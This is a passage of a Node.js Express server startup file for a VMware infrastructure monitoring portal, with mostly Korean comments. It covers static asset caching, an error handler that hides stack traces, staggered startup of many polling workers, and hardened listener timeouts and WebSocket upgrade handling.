    setHeaders: (res) => res.setHeader('Cache-Control', 'no-cache, must-revalidate'),
  }));
}

// Serve the built web client when it exists (production single-port mode).
if (fs.existsSync(config.webDist)) {
  // v2.596(감사 PERFWEB-02): 해시 자산(JS·CSS)은 gzip 으로 보낸다 — 파일마다 한 번 비동기 압축 후 재사용(util/staticGzip.js).
  app.use(createStaticGzip(config.webDist));
  // Hashed assets can cache forever; index.html must never be cached so the
  // browser always picks up new asset hashes after an upgrade.
  app.use(express.static(config.webDist, {
    setHeaders: (res, filePath) => {
      if (filePath.endsWith('index.html')) res.setHeader('Cache-Control', 'no-cache, must-revalidate');
      else if (filePath.includes(`${path.sep}assets${path.sep}`)) res.setHeader('Cache-Control', 'public, max-age=31536000, immutable');
    },
  }));
  app.get('*', (req, res, next) => {
    if (req.path.startsWith('/api')) return next();
    // v2.767(점검 R2-B4-3): /intro 아래에서 정적 파일이 없으면 메인 SPA 를 주지 않는다(INTRO_CSP 가 붙은 채 메인 앱이 뜬다).
    if (isIntroPath(req.path)) return res.status(404).end();
    // A missing file with an extension (e.g. a stale asset hash) must 404 — never
    // return index.html for it, or the browser executes HTML as JS and shows a blank page.
    if (path.extname(req.path)) return res.status(404).end();
    res.setHeader('Cache-Control', 'no-cache, must-revalidate');
    res.sendFile(path.join(config.webDist, 'index.html'));
  });
}

// ── 전역 에러 핸들러(마지막 미들웨어) ────────────────────────────────────────
// ⚠ 이 핸들러가 없으면 라우트에서 throw 된 예외를 express 기본 finalhandler 가 처리하는데,
// finalhandler 는 `process.env.NODE_ENV || 'development'` 로 환경을 판정한다. 이 프로젝트는
// systemd 유닛/portal.env 어디에도 NODE_ENV 를 설정하지 않으므로 항상 'development' 이 되어
// **500 응답 본문에 스택 트레이스가 그대로 실린다**(절대경로·모듈 구조·내부 함수명 노출).
// 4-인자 시그니처(err, req, res, next)를 유지해야 express 가 에러 핸들러로 인식한다 — next 를
// 지우면 일반 미들웨어가 되어 이 방어가 통째로 사라진다.
app.use((err, req, res, _next) => {
  const status = Number(err?.status || err?.statusCode) || 500;
  // 본문 파서(express.json)가 던지는 400/413 은 클라이언트 실수라 사유를 알려주는 편이 낫다.
  const clientFault = status >= 400 && status < 500;
  try {
    pushLog(status >= 500 ? 'error' : 'warn', `unhandled ${req.method} ${scrubEventPath((req.originalUrl || '').split('?')[0])} ${status}: ${err?.stack || err}`);
  } catch { /* 로깅 실패가 응답을 막지 않게 */ }
  // v2.591(3차 감사 PR-6): 엣지 push 가 **본문 파서 단계**에서 거부되면(413 한도 초과·400 깨진 JSON) 중앙 라우터의 수신 훅까지
  //   가지 못해 거부 기록(ingestReject)에 **아무것도 남지 않았다** — 데이터 흐름 지도·인벤토리 점검이 그 경로를 계속 '정상' 으로
  //   말했다. 여기서 토큰으로 이름을 가리고(개별 토큰이면 그 이름, 아니면 주장된 이름 — 검증 안 됨) 기록한다.
  // 반증 D7: `/api/central` 아래 요청인지는 recordCentralBodyReject 가 가른다(express 마운트와 같은 접기 — 대소문자 · 절대형 요청줄). 여기서 글자로 가르지 말 것.
  if (clientFault) {
    try {
      // v3.131.1(재현): 예전에는 인증 실패 요청을 '(unknown)' 이름 + **요청 원문 경로**로 적었다 — 토큰 없는 깨진 JSON 40건이 데이터 흐름 지도에
      //   가짜 엣지 '(unknown)' 과 요청자가 고른 글자의 빨간 경로 32개를 만들었다(라우터 훅은 v2.599 에 고쳤고 이 자리만 빠져 있었다).
      //   이름 · 경로 칸은 라우터 훅과 같은 함수로: 인증 실패 = 한 칸 · 경로 = 선언 경로 또는 '(없는 경로)' 한 칸.
      recordCentralBodyReject(req, { status, err });
    } catch { /* 진단은 best-effort */ }
  }
  if (res.headersSent) return res.destroy?.();
  res.status(status).json({
    ok: false,
    error: clientFault ? (err?.type === 'entity.too.large' ? 'payload too large' : 'bad request') : 'internal error',
  });
});

// 메인 수집(vCenter)만 즉시 기동하고, 보조 폴러들은 초기 기동을 스태거(분산)해
// 부팅 직후 동시 폴링으로 인한 CPU 스파이크를 평탄화한다(이후 각자 주기 반복).
// CONFIG_DIR/vmware-portal-release 에 현재 버전을 명시(redhat-release 방식). 기동 시마다 갱신.
try { const rf = writeReleaseFile(); if (rf) console.log(`[release] ${rf} 기록`); } catch { /* best effort */ }
// 2026-10-09 검토 S-01·S-02: 장비 지문 신뢰 정책(새 설치 enforce / 기존 현장 observe)을 **장비가 등록되기 전에** 굳힌다.
// 늦게(첫 연결 때) 판단하면 새 설치에서 막 등록한 장비 때문에 '기존 현장' 으로 오판한다. 실패가 기동을 막지 않는다.
try {
  const pt = initPeerTrust();
  for (const [k, v] of Object.entries(pt.kinds || {})) {
    console.log(`[peer-trust] ${k} 정책 ${v.policy.mode}(${v.policy.source}${v.policy.origin ? ' · ' + v.policy.origin : ''}) · 승인 ${v.counts.approved} · 관찰 ${v.counts.observed} · 대기 ${v.counts.pending}`);
  }
} catch (e) { console.warn(`[peer-trust] 초기화 실패(${e?.message || e}) — 연결 시점에 다시 판단합니다`); }
try { loadCaBundle({ force: true }); } catch (e) { console.warn(`[tlsTrust] 사설 CA 번들 로드 실패(${e?.message || e})`); }
// 스토리지 사용량 보존 기간(v2.531) — **스태거에 넣지 않는다.** 폴러가 첫 용량 점을 적재하면
// 그 안에서 prune 이 돌 수 있으므로, 사용자가 지정한 보존값이 그 전에 DB 모듈에 들어가 있어야
// 한다(스태거로 늦게 주입하면 첫 prune 이 기본값 기준으로 돌아 더 지울 수 있다).
try { applyGrowthSettings(); } catch (e) { console.warn(`[storage-growth] 보존 설정 적용 실패(${e.message}) — 기본값으로 동작`); }
// v2.534: VMAX/PowerMax 사용량 기준 변경(할당 → 실제 기록량)으로 **이전 이력은 이어 붙일 수 없다**.
// 그 장비들의 용량 이력만 1회 지우고(마커로 재실행 방지) 재시작 사실을 남긴다 — 그대로 두면
// 증가량 화면에 전환일 하루치 '거짓 감소'(수 PB)가 찍힌다. 실패해도 기동을 막지 않는다.
runCapacityBasisMigration()
  .then((r) => { if (r.ran) console.log(`[storage] 용량 기준 변경 — 장비 ${r.devices}대 이력 ${r.rows}행 재시작(v2.534)`); })
  .catch((e) => console.warn(`[storage] 용량 이력 재시작 실패(${e.message}) — 증가량 화면에 기준 변경 구간이 남을 수 있습니다`));
// v2.541: 수집 실패 스냅샷에서 들어온 **0 바이트 용량 행**을 1회 정리한다(사용자 신고 —
// SSH 인증 실패로 전 섹션이 '건너뜀' 인 장비의 추이가 `0.0 TB` 선으로 그려졌다). 지금 코드의
// 적재 경로 두 곳은 모두 `capacityPointEligible`(v2.531)에 막히므로 새로 생기지는 않는다.
// ⚠ 장비 이력을 통째로 지우지 않고 **그 행만** 지운다(위 마이그레이션과 의도적으로 다르다).
runZeroCapacityPurge()
  .then((r) => { if (r.ran && r.rows) console.log(`[storage] 0 바이트 용량 행 정리 — 장비 ${r.devices}대 ${r.rows}행 제거(v2.541)`); })
  .catch((e) => console.warn(`[storage] 0 바이트 용량 행 정리 실패(${e.message}) — 추이 차트에 0 TB 점이 남을 수 있습니다`));
store.start();
try { startLogAnalysis(); } catch { /* 로그 분석 누적(v2.583) — 실패해도 서비스에 영향 없음(화면이 상태를 말한다) */ }
startStallWatch();     // v2.617: 워커 스레드가 메인 루프 멈춤을 감시(STALL_WATCH=0 이면 끔)
startLoadGovernor();   // 과부하 판정(1초 ELU · 5초 평균). LOAD_GOVERNOR=0 이면 끔 — 끄면 아무것도 미루지 않는다
startLoopLagMonitor(); // 이벤트 루프 지연 계측(additive·no-op-on-fail) — docs/ARCH-HEAVY-JOB-ISOLATION.md §10-0
try { pruneHangLog(); } catch { /* hang 로그 보존일 정리(기동 1회) — 실패 무시 */ }
try { enableSignatureLog(); } catch (e) { console.warn(`[upgrade] 서명 검증 기록을 읽지 못했습니다(${e?.message || e})`); } // v2.736.1: 재시작을 넘어 남긴다
upgradeManager.start();
// v3.78: 보안 서비스(별도 프로세스) — 주기 점검(stagger 안)보다 먼저. 길을 정하고(데모면 자식을 띄우고) 1분마다 다시 본다 · 실패해도 포탈 기동은 계속.
try { startOssecService(); } catch (e) { console.warn(`[ossec] 보안 서비스 기동 준비 실패: ${String(e?.message || e).slice(0, 200)}`); }
try { startSecfeed(); } catch (e) { console.warn(`[secfeed] 보안 자료 꾸러미 기동 준비 실패: ${String(e?.message || e).slice(0, 200)}`); }
const stagger = [
  startSelfRegister, // 엣지 자기등록(EDGE_MODE=all) — 중앙 수집 서버 목록에 자동 등록
  startIdracPoller, startIdracScanPoller, startNsxPoller, startAlertEngine, startMetricsSampler, startGpuGuestPoller, startPhysicalGpuPoller,
  startIpScanPoller, startIpamChangeNotify, startIpScanAgent, startCollectorPuller, startAgentScanner, startIdracScanWorker, startInventoryPush,
  startGpuGuestPush, startGpuGuestConfigPull, startUsersConfigPull, startPingWorker, startConfigPush, startFleetPush, startBackupScheduler, startLogPoller, startLogQueryWorker, startCaptureWorker, startCaptureMonitor, startLoginMonitor, startGuestScanScheduler, startOssecScheduler, startOsScanner,
  startActionWatch, // 공개 API 쓰기 — 승인된 실행의 결과 따라가기 · 만료 · 정리(1분 틱)
  startDbSizeSampler, startPingMonitor, startCertMonitor, startDailyReport, startSvcmonPoller,
  startCapacitySampler, startCapacityPush, startAuditPush, startVcRegistryPush, startIdracRangePush,   // startAuditPush: 엣지 작업 기록 → 중앙(D11 · D12 — CENTRAL_URL · 토큰 없으면 기동 안 함) · 리소스 적정성 진단 — 로컬 상시 샘플 + (엣지면) 중앙 push
  // 엣지 위임(RMA): 엣지는 결과를 밀어 올리고(push), 중앙은 무보고를 감시한다.
  // 둘 다 재진입 가드가 있고, 조건(CENTRAL_URL·토큰) 미충족이면 스스로 기동하지 않는다.
  startSvcmonPush, startSvcmonConfigPull, startSvcmonSilenceWatch,
  startSvcmonTrials, // v2.960 시험 점검 엣지 대기 이어 받기(파일에 남은 것만 · 시한이 지났으면 되돌린다) — 없으면 아무것도 하지 않는다
  startSettingsSyncDetector, // v3.8.0 Monitoring 설정 연동 — 5분마다 설정 카탈로그를 **읽기만** 해 새 항목·주소 변경·사라짐을 센다(네트워크 왕복 0) · 엣지는 기동하지 않는다
  startVmCloneScheduler, // VM 복제(백업식) — 60초 틱, 재진입 가드 + 전역 직렬 실행 큐(runner)
  startVmBackupMail,     // 〃 실패 메일(v2.794) — 1분 틱, 엣지는 기동하지 않는다
  startVmCloneWorker,    // 〃 법인 위임(v2.793) — 엣지가 담당 vCenter 의 잡 정의·작업을 당기고 상태를 올린다. 재진입 가드, CENTRAL_URL 미설정이면 자기기동 안 함
  startBareosGroupScheduler, // 〃 백업 그룹 예약 실행(v2.830) — 30초 틱, 회차를 보내기 전에 파일에 남긴다(한 번 이하) · 엣지는 기동하지 않는다
  startBareosPoller, // Bareos VM 백업(v2.820) — 설정 주기, 할 일이 없으면 접속 안 함 · 10틱마다 대조
  startBareosMail,   // 〃 실패 메일(v2.822) — 1분 틱, 원장만 읽는다(Director 에 닿지 않는다) · 엣지는 기동하지 않는다
  startStaleAlert,   // 백업 안 된 VM 일일 메일(v2.838) — 1분 틱 · 정한 시각에 하루 한 번 · 데모 · 엣지는 보내지 않는다
  startBareosHealth, // Bareos 사전 점검(v2.892) — 1분 틱 · 정한 시각에 하루 한 번 · 엣지 대행으로 vCenter:443 · 지문 · 디스크 · 데모 · 엣지는 돌지 않음
  startBareosDigest, // Bareos 일일 요약 메일(v2.862) — 1분 틱 · 정한 시각에 하루 한 번(실패 30분 뒤 · 3번) · 원장만 읽는다 · 데모 · 엣지는 보내지 않는다
  startDrRunner,     // Bareos 재해 복구 복구 순서 — 30초 틱 · 상태 파일로 이어 가기 · 엣지는 기동하지 않는다
  startRehearsal,    // Bareos 복원 검증(v2.862) — 1분 틱 · 기본 꺼짐 · 회차는 보내기 전에 기록 · 엣지는 기동하지 않는다
  startBareosPolicy, // Bareos 정책 수집(v2.839) — 1분 틱 · 정한 시각에 하루 한 번(실패 30분 뒤 · 3번) · 엣지는 기동하지 않는다
  startStoragePoller, startStoragePush, startStorageConfigPull, // 스토리지 모니터링(v2.302) — 전부 재진입 가드, push/pull 은 CENTRAL_URL 미설정 시 자기기동 안 함
  startStorageCollectMail, // 〃 수집 실패가 이어질 때 메일(v3.90.0) — 1분 틱 · 자기 가드 · 처음 본 장비는 기준점만 · 엣지는 기동하지 않는다
  startNodeLoadPoller, // 〃 아이실론 노드 부하 표본(v2.932) — 수집 주기와 따로(기본 5분·중앙 배포값) · 재진입 가드 · 수집 주기와 장비 점유 공유 · 켜진 아이실론만
  startSanSwitchPoller, startSanSwitchPush, startSanSwitchConfigPull, // SAN 스위치(v2.410) — 동일 규약(재진입 가드 + 적응형 타이머)
  startStoragePerfNotify, // SAN 스토리지 성능 알림(v2.950) — 포트 사용량 수집 주기(하한 5분)마다 점검 → 전이만 알림(첫 틱은 기준) · 재진입 가드 · 엣지는 기동하지 않음
  startInspectScheduler, // PowerScale 주간 점검(v2.965) — 매주 정한 요일 · 시각 · 중앙 직접은 바로 · 위임은 엣지 요청 큐 · 놓친 회차는 기록만 · 엣지는 기동하지 않음
  startStoragePerfReport, // SAN 스토리지 성능 월간 보고서(v2.950) — 1분 틱 · 매달 정한 날 · 시각 · 놓친 회차는 기록만 · 엣지는 기동하지 않음
  startHypervPoller, startHypervConfigPull, // v3.133 Hyper-V — 같은 규약(재진입 가드 + 적응형 타이머 · push 는 주기 끝)
  startPduPoller, startPduPush, startPduConfigPull, // PDU(v2.424) — 동일 규약(자동 센서 탐지 + 재진입 가드 + 적응형 타이머)
  startCvpPoller, startCvpPush, startCvpConfigPull, // CVP(v2.608) — 기본 꺼짐 · push/pull 은 CENTRAL_URL 미설정이면 자기기동 안 함
  startCfgBackupWorker, startCfgMail, // CVP 설정 백업(v3.60) — 2분 틱(받을 때인지만 본다) · 재진입 가드 · 메일은 중앙만
  startL3Push,       // CVP 경로 표(v3.62 ⑭) — 2분 틱 · 엣지면 바뀐 장비 push · 한 시간마다 오래된 줄 정리 · 재진입 가드
  startFlowWorker,   // CVP 트래픽 흐름(v3.62) — 수신기(꺼짐이면 소켓 없음) + 60초 틱(정리 · 하루 묶음 · 엣지 push) · 재진입 가드
  startSanSwitchPerfPoller, // SAN 포트 사용량(v2.411) — 설정에서 꺼져 있으면 틱만 돌고 아무것도 안 한다
  startSanSwitchPerfPush,   // 〃 엣지→중앙 중계(v2.423) — CENTRAL_URL 미설정이면 자기기동 안 함, 커서 방식
  startRelayCheckPoller,    // HAProxy 경로 점검(v2.429) — 설정 꺼짐이면 틱만 돌고 아무것도 안 함
  startBmstorPoller, // 베어메탈 스토리지(v2.340) — 30초 틱 + 재진입 가드, 등록 0대면 대기
  startDemoPurgeWatch, // 데모 시드 정리(v3.76.0) — live 면 5초 뒤 · 60초마다(live 구간마다 처음 5번만 실제로 본다) · 데모 표지가 있는 것만 · 데이터 소스를 못 읽으면 지우지 않음 · 감사
  startRackDemoWatch, // 랙 실장도 데모 원장(2026-12-03) — mock 이면 준비되는 대로 한 번 넣기(20초 · 30분까지 · 빈 원장에만) · 아니면 손대지 않은 데모 원장 정리 한 번
  startRackMaterialWatch, // 랙 실장도 가림 재료 흡수(2026-11-27) — 60초 틱 + 재진입 가드 · 원장 파일(rack.db)이 있을 때만 · 등록부만 읽는다(네트워크 왕복 0)
  startBmstorHistory, // 〃 12시간 이력(v2.635) — 60초 틱 + 재진입 가드, 슬롯당 1회(부분 합이면 새 수집마다 보강)
  startBmstorWorker, // 〃 폴링 위임 워커(v2.341) — CENTRAL_URL 미설정이면 자기기동 안 함
  startHoldPurge,    // 키볼트 가져오기의 접속 시험 대기(단계 3) — 한 시간마다 시한(7일)이 지난 비밀번호를 지운다 · 지울 것이 없으면 파일에 손대지 않는다
  () => startGpuAllocHistory(() => store.get()), // GPU 할당율 일 단위 이력(v2.939) — 기동 2분 뒤 첫 회 · 1시간 · 재진입 가드 · vCenter 왕복 0
  startVmtrackPoller, // VM 수량 추이(v2.345) — 60초 틱, 슬롯(00/12시) 미기록 시에만 수집 + 재진입 가드
  startSnapHistPoller, // VM 별 스냅샷 이력(v3.26.0) — 60초 틱, 하루 1번(기본 3시 뒤) 미기록 vCenter 만 · 재진입 가드 · vCenter 왕복 없음
  startVmHygieneNotifier, // VM 스냅샷 정책 일일 알림(v2.698) — 10분마다 확인, 설정이 켜졌을 때만 하루 1회
  startVmDnsHistory, // VM DNS 변경 이력(v2.696) — 적응형 타이머(기본 10분) + 재진입 가드, 스냅샷만 비교(vCenter 왕복 0)
  startDirUsageScheduler, // 폴더 사용량 Top-N 리포트(v2.454) — 60초 틱 + 재진입 가드, 설정 꺼짐이면 결과 수거만
  startGuestDiskPoller, // 게스트 디스크 회수 리포트(v2.459) — 60초 틱, opt-in(기본 꺼짐)·주기 경과 시에만 수집 + 재진입 가드
  resumeInstallJobs, // v2.844 Bareos 완전 설치 — 러너 상태 이어 읽기(업로드·중앙 단계 중이던 것은 '끊김' 실패로 — 다시 시도 가능)
  startSshAccessScheduler, // v3.9.0 SSH 공용 접속 주기 점검(첫 실행 90초 뒤 · 10분마다) — 키 원문 지문 대조 · 받는 곳 · 사용 기록 쓰기
  resumeHostAccessPending, // 호스트 접근 제어(v2.485) — 확정 대기(commit-confirm)가 남아 있으면 기한을 이어받아 자동 되돌림 타이머 재무장
  startPowerWatch,      // VM 전원 구간(v3.39.0) — 60초 틱, 10분마다 스냅샷 전원 상태 diff 만 기록 + 첫 관측 때 VM 추적 기록으로 소급 + 재진입 가드, vCenter 왕복 없음
  startOsRecorder,      // 실제 OS 기록(v3.69) — 60초 틱, 스냅샷의 Tools 보고 중 관측 시각이 앞으로 간 VM 만 + 재진입 가드 · 긴급중단 보류 · vCenter 왕복 없음 · 엣지는 기동하지 않는다
  startPowerOffPoller,  // 전원 꺼짐 점검(v2.484) — 60초 틱, 설정 주기(기본 6h) 경과 시 스냅샷의 꺼진 VM 관측 적재 + 재진입 가드, vCenter 왕복 없음
  startInvArchive,      // 인벤토리 보관(v3.86) — 60초 틱, 스냅샷만 읽음(정상 vCenter 최근본 · 끊김 순간 장애 직전 · 급감 시 급변 직전) + 재진입 가드 · 일 세대는 따로 도는 실행기 · 엣지는 자기기동 안 함
  startInvLivePush,     // 〃 엣지→중앙 push(v3.86) — 자기 vCenter 실시간 칸 하루 한 번. CENTRAL_URL·pushInvLive 미충족이면 자기기동 안 함
  startGuestDiskPush,   // 〃 엣지→중앙 push(v2.466) — site 모드 vCenter 의 guest.disk 를 엣지가 수집해 중앙에 올림. CENTRAL_URL·pushGuestDisk 미충족이면 자기기동 안 함
  startVmSeriesPoller,  // 실시간 스파이크 수집(v2.510) — 적응형 타이머(기본 50분) + 재진입 가드 + 동시성 4 + 디스크 가드. opt-in(기본 꺼짐). 엣지면 저장 후 중앙 push
  startVmSeriesConfigPull, // 〃 중앙→엣지 설정 pull(v2.510) — CENTRAL_URL 미설정이면 자기기동 안 함
  startCurUserPoller,   // '현재 사용자'(v2.520) — 적응형 타이머(기본 10분) + 재진입 가드 + 동시성 제한. opt-in(기본 꺼짐). 게스트 계정 없이 config.extraConfig 만 읽는다
  startHzSessionPoller, // Horizon 실시간 사용자(v2.525) — 적응형 타이머(기본 5분) + 재진입 가드 + 서버당 시한. opt-in(기본 꺼짐). 기존 horizon.json 자격증명을 재사용한다
  startCurUserConfigPull, // 〃 중앙→엣지 설정 pull(v2.520)
  startOsScanPush,        // 실제 OS 5단계(v3.73) — 엣지 게스트 조회 결과 push(2분 확인 · 바뀐 것이 있거나 한 시간마다)
  startOsScanConfigPull,  // 〃 중앙→엣지 게스트 조회 설정 pull(10분)
  // 파트 장애(v2.547) — 엣지는 로컬 스냅샷을 판정해 **장애만** 중앙에 push 하고,
  // 중앙은 직접 수집분 + 엣지 보고를 합쳐 전이(열림/변화/해소)를 계산해 DB 에 남기고 알린다.
  // 둘 다 opt-in/조건부이며(PARTFAULT_ENABLED · CENTRAL_URL) 왜 안 도는지 로그가 말한다.
  startPartFaultPoller, startPartFaultPush, startPartFaultConfigPull, startBmUsageConfigPull,
  startBmOnboardPull, // 7b 서버 등록 배포(중앙 → 엣지) — CENTRAL_URL 미설정이면 자기기동 안 함
  startBmMaintPull, // 8a 정비 창 배포(중앙 → 엣지) — CENTRAL_URL 미설정이면 자기기동 안 함
  startBmFoldersPull, // v2.996 물리서버 폴더 사본(중앙 → 엣지) — CENTRAL_URL 미설정이면 자기기동 안 함
  startDiskBadJobs, startDiskBadEdge, // 디스크 배드 섹터 이력(v3.8.0) — 자동 점검은 설정에서 켤 때만 · 엣지 워커는 CENTRAL_URL 미설정이면 자기기동 안 함
  startEdgeLogWorker,
  startBmUsagePoller,
  startLinkCheckPoller,
  startLinkCheckWorker,
  startSvcStatusPoller,
  startSvcStatusWorker,
  startIsiduPoller, startIsiduPush, startIsiduConfigPull, startIsiduDigest, startIsiduTargetMail, startIpamReport, startPeriodicReport, // 아이실론 디렉터리 사용량(v2.736) — 대상이 없으면 틱만 돈다 · push/pull 은 CENTRAL_URL 미설정이면 자기기동 안 함
  startGuestPartMail, // 게스트 파티션 사용률 메일(v2.749) — 엣지는 기동하지 않는다 · 메일 설정이 꺼져 있으면 틱만 돈다
  startVeeamPoller, startVeeamPush, startVeeamConfigPull, startVeeamSnapWarmup, startVeeamSnapCollector, startEmPoller, startLicenseWatch, // Veeam 백업 상태(v2.751) — 서버 0대면 틱만 돈다 · push/pull 은 CENTRAL_URL 미설정이면 자기기동 안 함 · 전용 수집기(v2.765)는 로그 수집 주기로 Veeam 계정 이벤트만
  startPwRotateWorker, startPwRotateTick, // 관리자 비밀번호 일괄 변경(v3.92) — 워커는 CENTRAL_URL 미설정이면 자기기동 안 함 · 틱은 엣지에서 돌지 않는다
  startBareosConfigPull, startBareosOpWorker, startOnefsOpWorker, // Bareos 법인 Director 엣지 대행(v2.824) — CENTRAL_URL 미설정이면 자기기동 안 함
  startVeeamRunTracker, startVeeamRunWorker, // Backup 백업 실행(v2.818) — 중앙: 세션 추적(20초 · 재진입 가드) · 엣지: 대행 워커(CENTRAL_URL 미설정이면 자기기동 안 함)
  startFocusMon, startFocusMonWorker, // 집중 모니터링(v2.976) — 수집이 없으면 틱만 돈다(SSH 0) · 엣지 워커는 30초마다 목록만 묻는다
  startXferSpeedPoller, // 법인 간 전송 속도(v2.735) — 적응형 타이머(기본 30분) + 재진입 가드 + 주기 예산. 중앙 전용·opt-in
  startAssetMail, // 인프라 자산 주간 메일 — 30초 틱 · 중앙 전용 · 기본 꺼짐
  startStorageUsageMail, // 스토리지 사용량 예약 메일(v2.789) — 30초 틱 · 중앙 전용 · 기본 꺼짐(켜지 않으면 할 일 없음)
];
/*
 * v2.613 RUNTIME2613-06: 간격 1.5초 × 74개 = 마지막 폴러가 부팅 110초 뒤에 켜지고, 그 위에 각 모듈의 firstDelayMs(45~90초)가
 *   더해져 꼬리 기능(bmusage·파트 장애·통신 점검)의 첫 실행이 2.5~3.5분이었다. 목록이 늘수록 선형으로 밀리는 구조라
 *   간격을 **총량으로** 정한다 — `min(1500, floor(60000 / N))` 이면 마지막 기동이 항상 60초 안이다(74개면 810ms).
 *   CPU 평탄화(스태거의 본래 목적)는 그대로다. firstDelayMs 는 각 모듈의 것이라 손대지 않는다.
 */
try { startIssueNotify(); } catch (e) { console.warn(`[issues] 알림 기동 실패: ${e?.message || e}`); }
try { startIssueAutomation(); } catch (e) { console.warn(`[issues] 자동화 규칙 기동 실패: ${e?.message || e}`); }
startAlertIssues().catch((e) => console.warn(`[issues] 다른 알람 자동 등록 기동 실패: ${e?.message || e}`));
const STAGGER_STEP_MS = Math.min(1500, Math.floor(60_000 / Math.max(1, stagger.length)));
stagger.forEach((start, i) => setTimeout(() => { try { start(); } catch (e) { console.error('[start] 폴러 기동 실패:', e?.message); } }, i * STAGGER_STEP_MS).unref?.());
// v2.737: 이전 프로세스가 끝내지 못한 스캔(아이실론 du·iDRAC 대역·IP 대역)을 재개 — 재개 함수는 각 폴러 모듈이 import 될 때 등록한다.
try { scheduleScanResumes(); } catch (e) { console.warn(`[scan-journal] 재개 예약 실패: ${e?.message || e}`); }

// 2026-10-09 검토 S-09: 리스너는 util/httpsServer.js 가 만든다 — TLS_CERT_FILE·TLS_KEY_FILE 을 주면 HTTPS(opt-in),
// 없으면 예전과 같은 평문 HTTP. 설정이 틀리면 평문으로 내려가지 않고 기동을 멈춘다(fail-closed).
// `server` 는 리스너 묶음(close·closeAllConnections·closeIdleConnections)이다 — 아래 종료 경로가 그대로 쓴다.
let server;
try {
  server = createPortalServers(app, { port: config.port });
} catch (e) {
  console.error(`[listen] ${e?.message || e}`);
  process.exit(1);
}

/** 리스너 하나마다 같은 규칙을 건다(평문 + TLS 동시 리스닝이면 둘 다). */
function wireListener(server, port) {
  // 고RTT·대용량 push(분산 에이전트의 인벤토리/번들)를 고려한 명시적 서버 타임아웃.
  // - keepAliveTimeout: 기본 5s는 고RTT 클라이언트의 유휴 keep-alive 소켓을 너무 빨리 끊어
  //   재연결 churn/죽은 소켓 재사용을 유발 → 75s로 상향.
  // - headersTimeout는 keepAliveTimeout보다 커야 함(Node 권장). requestTimeout은 느린 대용량
  //   업로드가 중간에 끊기지 않도록 넉넉히(0=무제한 대신 명시적 큰 값).
  // 55회차 #10: 음수를 주면 헤더 · 요청 시한 검사가 꺼졌다(slowloris 방어) — 양수만(envPositive)
  server.keepAliveTimeout = envPositive(process.env.SERVER_KEEPALIVE_MS, 75_000);
  server.headersTimeout = envPositive(process.env.SERVER_HEADERS_TIMEOUT_MS, 90_000);
  server.requestTimeout = envPositive(process.env.SERVER_REQUEST_TIMEOUT_MS, 600_000);

  // listen 오류(포트 충돌/특권포트 등)를 명확히 안내. 특권포트(<1024) EACCES가 흔한 원인.
  server.on('error', (err) => {
    if (err.code === 'EACCES') console.error(`[listen] 포트 ${port} 권한 거부(EACCES). 1024 미만 특권포트입니다. PORT·TLS_PORT 를 1024 이상(예: 4000)으로 설정하세요. (portal.env 확인)`);
    else if (err.code === 'EADDRINUSE') console.error(`[listen] 포트 ${port} 이미 사용 중(EADDRINUSE). 다른 프로세스가 점유 중이거나 PORT·TLS_PORT 를 바꾸세요.`);
    else console.error('[listen] 서버 시작 실패:', err);
    process.exit(1);
  });

  // Browser SSH/RDP consoles (WebSocket upgrades on /api/remote/ssh and /rdp). https 서버에도 같은 'upgrade' 가 온다.
  attachSshGateway(server);
  attachRdpGateway(server);
  // 미일치 경로 upgrade 는 소켓을 파기한다(v2.322 보안 감사): Node http 서버는 'upgrade' 리스너가
  // 하나라도 있으면 미처리 소켓을 자동으로 닫지 않고 리스너에 위임한다. 위 두 게이트웨이는 자기
  // 경로가 아니면 return 만 하므로, catch-all 이 없으면 임의 경로 + Upgrade 헤더로 소켓/FD 를 무한
  // 점유하는 무인증 DoS 가 가능했다. 마지막에 등록해 앞선 핸들러가 처리하지 못한 소켓만 파기한다.
  server.on('upgrade', (req, socket) => {
    let p = '';
    try { p = new URL(req.url, 'http://localhost').pathname; } catch { /* 파싱 실패 = 미일치 */ }
    if (p !== '/api/remote/ssh' && p !== '/api/remote/rdp') { try { socket.destroy(); } catch { /* already gone */ } }
  });
}
for (const l of server.servers) wireListener(l.server, l.port);

// v2.847 C2-2(Bareos 2회차 점검 — 재현): 진행 중이던 완전 설치(원격 단계 · 되돌리기)의 서버 잠금을 **HTTP 를 열기 전에** 다시 쥔다 — 이어 읽기(resumeInstallJobs)는
//   기동 스태거로 약 39초 뒤에 돌아, 그 사이 같은 Director 의 법인별 설정 · 자동 설정이 재설치 원격 단계와 겹칠 수 있었다. 이어 읽기의 kick 이 이 잠금을 넘겨받는다.
try { reserveInstallResumeLocks(); } catch (e) { console.warn(`[bareos] 완전 설치 잠금 선점 실패: ${String(e?.message || e).slice(0, 200)}`); }

server.listen(() => {
  const st = tlsListenerStatus();
  console.log(`\n  VMware Global Monitoring Portal — API`);
  if (st.tls) console.log(`  ▸ listening on https://localhost:${st.tlsPort}${st.httpAlso ? `  (+ 평문 http :${st.httpPort} — TLS_HTTP_ALSO)` : ''}`);
  else console.log(`  ▸ listening on http://localhost:${config.port}  (평문 HTTP — TLS_CERT_FILE·TLS_KEY_FILE 미설정)`);
  console.log(`  ▸ data source: ${config.dataSource}`);
  // v2.451: DB 저장 경로를 기동 로그에 남긴다 — 옮겼는데 권한 문제로 폴백된 경우를 여기서 알 수 있다.
  console.log(`  ▸ db dir: ${config.dbDir || `${config.configDir} (기본)`}`);
  console.log(`  ▸ poll interval: ${config.pollIntervalMs / 1000}s`);
  console.log(`  ▸ auth: ${config.auth.enabled ? 'enabled' : 'disabled'}\n`);
  // 2026-10-09 S-09: 엣지의 CENTRAL_URL 이 평문 http 면 토큰이 평문으로 흐른다 — 기동 때 한 줄로 알린다.
  try { const cu = centralUrlTransport(config.agent?.centralUrl); if (cu.insecure || (cu.configured && !cu.scheme)) console.warn(`[wan] ⚠ ${cu.warning}`); } catch { /* 경고 실패가 기동을 막지 않게 */ }
  // OTP 전용 정책에서 로그인 가능한 관리자가 하나도 없으면 콘솔 등록 절차를 안내(조용한 잠금 방지).
  try { warnIfNoOtpAdmin(); } catch { /* 안내 실패가 기동을 막지 않게 */ }
  startRuntimeCheck().catch(() => {}); // 2026-10-09 검토 I-06: 비동기 — 기동을 막지 않는다. 끝나면 '[runtime] Node v… — …' 한 줄(불일치·비지원은 warn)
  // v2.443: 차단이 들어오기 전에 저장된 목(가짜) 인벤토리를 1회 정리한다 — 업그레이드만 해도
  // 중앙 화면에서 데모 사이트('east us' 등)가 사라진다(사용자 신고).
  try { pruneMockInventory(); } catch { /* 정리 실패가 기동을 막지 않게 */ }
